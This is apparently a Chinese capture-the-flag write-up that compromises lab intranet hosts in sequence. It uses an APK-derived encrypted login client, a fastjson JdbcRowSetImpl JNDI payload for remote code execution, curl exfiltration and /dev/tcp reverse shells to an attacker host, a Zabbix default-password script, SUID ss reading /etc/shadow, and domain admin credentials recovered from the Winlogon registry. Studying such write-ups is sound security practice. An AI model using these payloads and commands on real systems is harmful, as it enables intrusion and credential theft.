
因为我们后边看到要经常从本地去访问这些机器，所以我们开一个隧道

一般都是Stowaways或者frp穿透，不过我们都有ssh了，直接ssh动态转发就好了

```
ssh -i gw_ed25519 -N -D 127.0.0.1:1080 -o ServerAliveInterval=10 -o ServerAliveCountMax=3 root@8.130.159.121
```

-N是不执行远程命令，只做转发

-D 127.0.0.1:1080是在本地1080端口开一个SOCKS5代理，请求经过ssh到宿主机，再从宿主机进内网

之后加个socks5h://127.0.0.1:1080就能直接访问内网的地址，socks5h的h是域名解析也交给代理那一头去做

![](./images/31.webp)

之后我们三台机子，怀疑是剩下的三个flag，那就先看172.16.22.88这台机子

直接访问<http://172.16.22.88:80看看>

![](./images/32.webp)

发现是一个政务内网资源下载中心，点击下载就可以直接下载，下载后是一个zst.apk

![](./images/33.webp)

再看看另一个端口，发现直接http访问是报错页面，路径没扫到什么，怀疑可能是apk里边在调用

![](./images/34.webp)

### 3，apk分析

我们拆开APK看看服务

![](./images/35.webp)

发现在MainActivity里边有sendLoginRequest，发登录请求的类，但是这边显示反编译失败了

主要原因这边也写了，因为该方法的指令数量多达1095条

如果我们把代码注释级别修改为DEBUG我们就能直接看见底层的原始字节码了

```
jadx --single-class com.example.Mobile.MainActivity --single-class-output MainActivity_badcode.java --show-bad-code --comments-level debug --no-res zst.apk
```

我们可以直接用命令

只反编译这一个类，然后把反编译之后的结果保存到一个java文件

核心参数是这两条

```
--show-bad-code --comments-level debug
```

即显示错误代码，把注释级别设置为debug级别

所以利用这条命令，我们即可看见这一部分

![](./images/36.webp)

接下来就是审计java代码了

```
d2 = {"Lcom/example/Mobile/MainActivity;", "Landroidx/activity/ComponentActivity;", "<init>", "()V", "onCreate", "", "savedInstanceState", "Landroid/os/Bundle;", "LoginScreen", "(Landroidx/compose/runtime/Composer;I)V", "sendLoginRequest", "", "serverUrl", HintConstants.AUTOFILL_HINT_USERNAME, HintConstants.AUTOFILL_HINT_PASSWORD, "app_debug", "message"}
```

主要带着五个问题去看

往哪发，发什么，怎么保护，密钥从哪来，回来什么格式

首先看往哪发

![](./images/37.webp)

直接对url定位并查看上下文即可发现，<http://172.16.22.88:8080/api/login>

符合我们之前的猜想，这个ip的8080端口就是在apk内部进行调用

之后看发什么

![](./images/38.webp)

可以看到这边是POST请求发的原始字节流

之后看怎么保护的

![](./images/39.webp)

这边写的也很清楚

![](./images/40.webp)

每次我们请求都会生成新的AES密钥，长度128位，也就是16字节，且仅用于本次登录的JSON加密

![](./images/41.webp)

然后在这边可以看到会把username、password和LoginData先序列化成json文本

然后用AES-128-GCM加密，注意GCM的特点就是解密时候需要正确的IV和tag

![](./images/42.webp)

最后落到body的是Base64(IV||AES-GCM( 登录JSON)) 的UTF-8文本

![](./images/43.webp)

而密钥会以Base64(RSA_PKCS1(AES密钥))的形式放到请求头的X-Encrypted-Key

### 4，照着写个客户端

所以我们知道了发请求的步骤，我们可以直接照着写一个客户端

公钥我们直接从APK里边抠出来，写死在脚本里边就好了

```
import argparse
import base64
import json
import os
import sys

import requests
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import padding
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

DEFAULT_PUBKEY = (
    "MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAnKum2FOeaPQumhLBpRauv+OMB6pkdqACjbZYkzzP8CZgjwEwmKauXL"
    "xzur1beldNDlVnUs83CnnvanPIYW3oP56t0SoqDmWviBTBJ2aCjtrztFYjBixZEYJ2Exp9f6cdFuSMiucPyuhwY8AuFWnGPJ3Mwt8L"
    "8ouV9Lc6Ptp67fCZ0aHr1BVu+pXvHVktbcmeCt+61dnyd9iXTDZfIQ9rwrDsTlkEYORN0hckpFWvgaoNXhXm60ioLkk/qtPZSjir"
    "0bpDL0w0iZ3+wRJLtUOe3KyGx+C00S5w2cM0Zw1XlmRQ08yj1nObVkaVsfEU8sSk/XFVnuCrO9YfQCa1uxm5ZQIDAQAB"
)

def encrypt(plaintext: bytes, pub_b64: str = DEFAULT_PUBKEY):
    aes_key = os.urandom(16)                     # KeyGenerator.getInstance("AES").init(128)
    iv = os.urandom(12)                          # GCM 标准 IV 长度, 与 Android 上 Cipher.getIV() 一致
    enc = Cipher(algorithms.AES(aes_key), modes.GCM(iv)).encryptor()
    ciphertext = enc.update(plaintext) + enc.finalize()
    body = base64.b64encode(iv + ciphertext + enc.tag)     # ArraysKt.plus(iv, encryptedData), doFinal 的输出自带 tag
    pub = serialization.load_der_public_key(base64.b64decode(pub_b64))
    enc_key = base64.b64encode(pub.encrypt(aes_key, padding.PKCS1v15()))
    return body, enc_key

def build(plaintext: str, pub_b64: str = DEFAULT_PUBKEY):
    body, enc_key = encrypt(plaintext.encode("utf-8"), pub_b64)
    return {"data": body, "headers": {"Content-Type": "application/octet-stream", "X-Encrypted-Key": enc_key}}

def send(url, plaintext, proxy=None, pub_b64=DEFAULT_PUBKEY, timeout=20):
    req = build(plaintext, pub_b64)
    proxies = {"http": proxy, "https": proxy} if proxy else None
    return requests.post(url, data=req["data"], headers=req["headers"], proxies=proxies, timeout=timeout)

def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--url", default="http://172.16.22.88:8080/api/login")
    ap.add_argument("--json", dest="plain", default='{"username":"admin","password":"admin"}',
                    help="要加密发送的 JSON 明文")
    ap.add_argument("--json-file", default=None, help="从文件读明文 JSON（推荐：命令行里不会丢引号）")
    ap.add_argument("--json-b64", default=None, help="明文的 base64（同样是为了绕开 shell 引号）")
    ap.add_argument("--dry-run", action="store_true", help="只打印将要加密的明文，不发请求")
    ap.add_argument("--proxy", default=None, help=" socks5h://127.0.0.1:1080 ")
    ap.add_argument("--pubkey-b64", default=DEFAULT_PUBKEY)
    a = ap.parse_args()
    if a.json_b64:
        a.plain = base64.b64decode(a.json_b64).decode("utf-8")
    elif a.json_file:
        with open(a.json_file, "r", encoding="utf-8") as f:
            a.plain = f.read().strip()
    if a.dry_run:
        print("[*] 明文:", a.plain)
        print("[*] 字节数:", len(a.plain.encode("utf-8")))
        return
    if a.save_pem:
        der = base64.b64decode(a.pubkey_b64)
        pem = serialization.load_der_public_key(der).public_bytes(
            serialization.Encoding.PEM, serialization.PublicFormat.SubjectPublicKeyInfo)
        open(a.save_pem, "wb").write(pem)
        print("[+] 公钥已存到", a.save_pem)
    print("[*] 明文:", a.plain)
    try:
        r = send(a.url, a.plain, a.proxy, a.pubkey_b64)
    except requests.exceptions.RequestException as e:
        print("[!] 请求失败:", e)
        sys.exit(1)
    print(f"[*] HTTP {r.status_code}  ({len(r.content)} 字节)")
    print(r.text)

if __name__ == "__main__":
    main()
```

于是我们可以直接对着<http://172.16.22.88:8080发请求了>

当然也有别的做法，比如用frida hook住sendLoginRequest，直接调App自己的加密函数，或者改smali重新打包

但这两种都得把APK真装起来，还得过Detector那一关

把算法抄出来最省事，而且–json后面换成任何内容都能发（注意一下这边直接贴可能被终端吃掉引号，放在file里边发最妥当

我们可以先试试看

```
python enc_client.py --proxy socks5h://127.0.0.1:1080 --json-file login.json
```

![](./images/44.webp)

服务端回的是用户名或密码错误，说明它确实把请求解开了，走到了查用户那一步，协议复现没问题

### 5，确认fastjson

![](./images/45.webp)

我们发现APK里客户端就在用fastjson，推测服务端解析很有可能也有利用fastjson解析json，但仅仅是推测，我们需要证实

于是我们想到fastjson的几个反序列化漏洞，看看有没有

而fastjson 的标志性风险点之一是autoType：当 JSON 中包含@type字段时，解析器可能根据该类名实例化对象。若服务端使用受影响版本且未开启 safeMode/未限制autoType，则可能触发危险类的Setter调用链。

因此本次验证假设若服务端使用fastjson且@type被处理

则提交特定@type的payload后，服务端可能实例化com.sun.rowset.JdbcRowSetImpl，并通过setDataSourceName与setAutoCommit触发 JNDI lookup，根据ldap://协议向测试机发起ldap请求

```
{
  "@type": "com.sun.rowset.JdbcRowSetImpl",
  "dataSourceName": "ldap://172.16.22.12:1389/a",
  "autoCommit": true
}
```

可以看到我们构造的这个payload

在发送前我们在宿主机nc 1389端口，于是反序列化后会按照LDAP协议发送一个BindRequest，被我们nc读到

但是nc只是一个简陋的TCP监听器，不会有响应，所以我们的请求报错是正常的

![](./images/46.webp)

而nc收到的内容，我们可以直接落盘然后xxd读

```
nc -lvnp 1389 > /tmp/cap.bin
xxd /tmp/cap.bin
```

![](./images/47.webp)

可以发现nc是读到了东西的

```
30 0c                LDAPMessage (SEQUENCE)，长度 12
02 01 01             messageID = 1
60 07                BindRequest（application tag 0），长度 7
02 01 03             version = 3
04 00                name = ""，空
80 00                simple 认证，密码空
```

0400和8000说明是匿名bind

这边坐实了我们刚刚的假设，我们nc接收到了连接，所以说明我们的@type是成功被解析的

而且之前的一系列假设都能证实，包括autoType开着，JdbcRowSetImpl实例化，等等

也确认了存在fastjson反序列化漏洞

### 6，利用反序列化漏洞RCE

接下来就是JNDI注入的标准套路：让目标来lookup一个我们控制的地址，回给它一个恶意的对象，在它那边触发代码执行

<https://github.com/vulhub/java-chains>

我们这边为了方便可以直接用java-chains来做，直接下载之后放到宿主机比较好，毕竟工具起了服务之后要接收内网那个地址回连的

![](./images/48.webp)

![](./images/49.webp)

直接./start.sh即可启动了，我们还可以动态转发到本机，看看ui页面

```
ssh -L 8011:127.0.0.1:8011 root@8.130.159.121
```

![](./images/50.webp)

![](./images/51.webp)

启服务的时候会给密码

![](./images/52.webp)

进入页面，我们这边就可以利用这个平台

注意这边我们最后使用的是RMI，因为LDAP把Java对象放在查询结果的javaSerializedData里

而这边JDK默认拒绝反序列化LDAP返回的javaSerializedData

但是RMI注册表的lookup返回值必须反序列化才能用，且不走那组检查，所以我们这边选择RMI来打

![](./images/53.webp)

直接选择RMI绕高版本JDK反序列化来构造payload，这边可以自定义路径，无所谓，选对链子就好

![](./images/54.webp)

```
{
    "@type": "com.sun.rowset.JdbcRowSetImpl",
    "dataSourceName": "rmi://172.16.22.12:50388/ok",
    "autoCommit": true
}
```

![](./images/55.webp)

执行的命令也可以在下边看见

由于这边Exec组件做的事情只有bash -c 我们的命令

stdout没有接回任何地方，所以我们看不见回显

我们找个可以看见回显的命令，比如先在宿主机nc，然后curl一下宿主机的1389端口，发现命令被成功执行

![](./images/56.webp)

所以我们其实也可以直接把内容收集起来发到我们监听的端口

```
{ id; ps aux; } | curl -s -d @- http://172.16.22.12:1389/recon
```

![](./images/57.webp)

可以看到我们已经成功打反序列化RCE了

### 7，反弹shell

我们RCE之后当然要继续拿shell，手段有很多，像之前一样传内存马当然也可以，也比较好，像第一台机子后边要持续利用的持久化比较重要
这边多展示一些以后也好找倒是，这边就直接反弹shell好了，继续监听1389端口

![](./images/58.webp)

链路这边直接选反弹shell

![](./images/59.webp)

在下边把ip和port一填就好了

成功反弹shell拿到内网这台机子的shell

```
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

升级成tty的shell

![](./images/60.webp)

### 8，读取flag2

![](./images/61.webp)

成功拿到第二个flag

## flag3

OK，我们继续看剩下几台内网机子，看172.16.22.14吧

172.16.22.14开着80和22，80是Apache的默认页

![](./images/62.webp)

我们之前flag2的过程里已经搭建好了代理隧道，直接利用那个代理去打这台机子即可

如果觉得全局代理太慢也可以指定拉，都可以其实

```
ssh -i ~/.ssh/gw_ed25519 -N -L 8080:172.16.22.14:80 \
  -o ServerAliveInterval=10 -o ServerAliveCountMax=3 \
  root@8.130.159.121
```

### 1，寻找漏洞点

当然是先看开着的80端口了，毕竟22端口我们暂时无法利用

80端口fscan已经嗅探过了是Apache2 Ubuntu Default Page，我们访问看看

![](./images/63.webp)

确实和嗅探的一致，扫一下服务在什么路径

```
dirsearch --proxy socks5h://127.0.0.1:1080 -u http://172.16.22.14:80/
```

![](./images/64.webp)

可以看到有zabbix服务，访问一下

![](./images/65.webp)

是一个登录页面，先找一下发现没有别的内容了，就这一个登录页面

所以我们的目标确认是进入后台了

### 2，进入后台

发现其实是默认的弱口令Admin:zabbix

![](./images/66.webp)

成功进入后台

![](./images/67.webp)

发现这边告警可以直接创建脚本执行

我们直接在这边执行反弹shell的命令其实就好了

### 3，反弹shell

在第一台机子监听一下4444端口

```
nc -nvlp 4444
```

然后我们往脚本里塞入反弹shell的命令

```
setsid /bin/bash -c '/bin/bash -i >& /dev/tcp/172.16.22.12/4444 0>&1' >/dev/null 2>&1 &
```

我们这边需要setsid，因为Zabbix给脚本有执行时间上限，如果不加的话30秒之后就断了

![](./images/68.webp)

我们来仪表盘让server执行一下脚本

![](./images/69.webp)

```
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

![](./images/70.webp)

升级tty脚本，成功反弹shell

![](./images/71.webp)

发现我们能看见flag在根目录，但是由于我们权限不足，无法读取

因此我们需要提权，或者至少以root权限读到flag

### 4，读取flag3

这边我们先进行基础探测，看看有没有提权点

```
find / -perm -4000 -type f 2>/dev/null
```

![](./images/72.webp)

发现了不应该拥有suid权限的ss命令

我们可以在这边找命令

<https://gtfobins.org/>

![](./images/73.webp)

可以看到这边直接给了ss的用法，不过只有读取文件的命令

看来没法直接考这个拿到root shell

```
ss -a -F /flag.txt
```

![](./images/74.webp)

不过读取flag还是能做到的

得到了flag

```
ss -a -F /etc/shadow
```

![](./images/75.webp)

ss只泄露第一行，不过我们shadow文件的root密码正好就第一行

所以我们也可以在这边试试看能不能爆破出root密码

不过成功率还是要看密码复杂度，这个太复杂，rockyou没能爆破出来

我们只能继续看flag4了

## flag4

最后flag4应该就是那个最后一台机子了

就是172.16.22.41

它开着445、88、389和5985，88是Kerberos，fscan直接认出来是个域控，域名叫ZWFW

### 1，flag3的线索

![](./images/76.webp)

在Zabbix我们还发现存在个用户ldapadmin

联想到我们之前就发现过域控机子有389端口的LDAP服务，怀疑可能有用

我们看看这个用户有没有什么信息，不过这边直接看看不见

想看具体信息，想到既然是zabbix应该是有数据库的，所以我们在靶机看看

![](./images/77.webp)

确实开着mysql服务

我们查询一下表，由于zabbix后台是默认弱口令，猜测数据库也是

发现账密为zabbix:password

```
mysql -h127.0.0.1 -uzabbix -ppassword -D zabbix
```

![](./images/78.webp)

我们进入mysql交互模式（请注意这边必须是tty终端才行

```
select userid, username, userdirectoryid, roleid
from users
```

![](./images/79.webp)

我们发现了userdirectoryid有两种，NULL和1

NULL有Admin和guest，应该是本机的，另外都是1，我们看看1是干啥的

```
select * from userdirectory where userdirectoryid=1\G
```

![](./images/80.webp)

说是idp_type=1，是LDAP

我们看看LDAP的连接细节

```
select * from userdirectory_ldap where userdirectoryid=1\G
```

![](./images/81.webp)

到了这边就很明确了，这个1就是域控那台机子的LDAP服务

这边还直接给了ldap的绑定密码

### 2，查看LDAP配置

```
ssh -i ~/.ssh/gw_ed25519 -N \
  -L 127.0.0.1:11390:172.16.22.41:389 \
  -L 127.0.0.1:15985:172.16.22.41:5985 \
  -o ServerAliveInterval=10 -o ServerAliveCountMax=3 \
  root@8.130.159.121
```

我们动态转发一下，方便我们直接在本机访问，主要是我们的机子工具多一些

然后我们尝试通过ldap的凭据查看域里边的一些数据

```
from ldap3 import Server, Connection, SIMPLE

HOST, PORT = "127.0.0.1", 11390
USER = "CN=ldapadmin,OU=Zabbix,DC=zwfw,DC=com"
PWD = "XpVLGkQHm8"
BASE = "DC=zwfw,DC=com"

srv = Server(HOST, port=PORT, get_info=None)
c = Connection(srv, user=USER, password=PWD, authentication=SIMPLE, receive_timeout=20)
print("bind:", c.bind())

c.search(BASE, "(sAMAccountName=ldapadmin)", attributes=["sAMAccountName", "memberOf"])
e = c.entries[0]
print("ldapadmin memberOf:", ", ".join(str(x) for x in e.memberOf))

for gname in ["zabbix_admin", "Remote Management Users", "Domain Admins"]:
    c.search(BASE, f"(&(objectClass=group)(cn={gname}))", attributes=["cn", "member"])
    if c.entries:
        members = c.entries[0].member.values if c.entries[0].member else []
        print(f"{gname} ({len(members)}):", ", ".join(str(m) for m in members[:6]))

c.search(BASE, "(objectClass=user)", attributes=["sAMAccountName"])
names = [str(x.sAMAccountName) for x in c.entries]
print(f"users ({len(names)}):", ", ".join(names[:14]), "...")
c.unbind()
```

![](./images/82.webp)

可以看到这边写了我们LDAP认证成功

展示了ldapadmin直接属于zabbix_admin组

且这个组本身是Remote Management Users的成员

```
ldapadmin ∈ zabbix_admin ∈ Remote Management Users
```

### 3，WinRM登录

我们知道Windows 签发登录令牌时会把嵌套组一层层展开，所以ldapadmin实际拥有Remote Management Users的权限

即其属于WinRM远程管理的准入组

```
$pw   = ConvertTo-SecureString 'XpVLGkQHm8' -AsPlainText -Force
$cred = New-Object System.Management.Automation.PSCredential('zwfw\ldapadmin', $pw)
Invoke-Command -ComputerName 127.0.0.1 -Port 15985 -Credential $cred `
  -Authentication Negotiate -ScriptBlock { whoami }
```

我们可以用刚刚那组凭据来对转发到本地的WinRM连接看看，验证一下

顺便执行whoami来验证当前登录的身份

![](./images/83.webp)

成功有了回显，说明了我现在已经可以在域控上以ldapadmin的身份来执行命令了

但是还不是域管的身份，我们继续探查

### 4，寻找域管凭据

```
Invoke-Command -ComputerName 127.0.0.1 -Port 15985 -Credential $cred `
  -Authentication Negotiate -ScriptBlock {
    reg query 'HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon' /v DefaultUserName
    reg query 'HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon' /v DefaultPassword
    reg query 'HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon' /v AutoAdminLogon
  }
```

![](./images/84.webp)

探查看看系统配置的默认登录用户名、默认登录密码和是否开启开机自动登录

发现AutoAdminLogon是1，即开着开机自动登录

而在这种情况下Windows会把密码以明文形式存在注册表里

而这个我们能读到

所以我们在注册表里成功得到了域管的账密

那自然可以以域管身份登录了

### 5，读取flag4

我们直接以域管身份登录看看

```
$pw2   = ConvertTo-SecureString 'a4Z6FcRYSp6LLSGO' -AsPlainText -Force
$cred2 = New-Object System.Management.Automation.PSCredential('ZWFW\administrator', $pw2)
Invoke-Command -ComputerName 127.0.0.1 -Port 15985 -Credential $cred2 `
  -Authentication Negotiate -ScriptBlock {  whoami  }
```

![](./images/85.webp)

成功登录，于是我们就可以直接读取flag了

```
Invoke-Command -ComputerName 127.0.0.1 -Port 15985 -Credential $cred2 `
  -Authentication Negotiate -ScriptBlock { cmd /c 'type C:\Users\Administrator\Desktop\flag.txt' }
```

![](./images/86.webp)

成功得到flag4

（其实也可以进交互式Enter-PSSession 127.0.0.1 -Port 15985 -Credential $c -Authentication Negotiate，不过这一套域控也没什么命令，直接写好像差不多）

## 尾语：

全部交完之后就可以获取我们的2025长城杯的徽章了

![](./images/87.webp)

想说的是做这套题主要还是由于看见了APK和域渗透，两个我比较想玩的内容

这边的APK分析还是很有意思的，还有为了这一篇我写的CVE审计的前置我感觉也很好玩

不过我还是水平太差，整个这样子的一篇文章前前后后写了整整一周，拖了快有一个月，写的也有点头大

一个人做这样子一套多维可能有些压力吧（）

唯一可能不足的是域控部分吧，感觉没怎么考域渗透，只是带到了一点点，有机会的话我其实很想玩磐石行动复赛的那几套域控，只是到处询问没有要来源码，有些可惜

不知道有没有人会看到这然后私发我一份磐石复赛源码（）
